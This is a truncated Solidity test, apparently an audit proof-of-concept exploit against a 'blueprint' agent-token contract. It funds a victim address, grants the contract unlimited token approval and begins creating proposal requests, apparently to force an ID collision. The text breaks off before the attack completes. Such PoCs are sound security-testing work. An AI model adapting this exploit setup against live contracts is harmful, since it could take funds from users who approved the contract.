// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L15_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xCAFE);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _collideProposal() private returns (bytes32 p1, bytes32 p2, bytes32 rid) {
        p1 = keccak256("p1");
        p2 = keccak256("p2");
        string memory rec = "rec";
        string memory url = "url";

        vm.startPrank(victim);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(p1, rec, url);
        bytes32 r2 =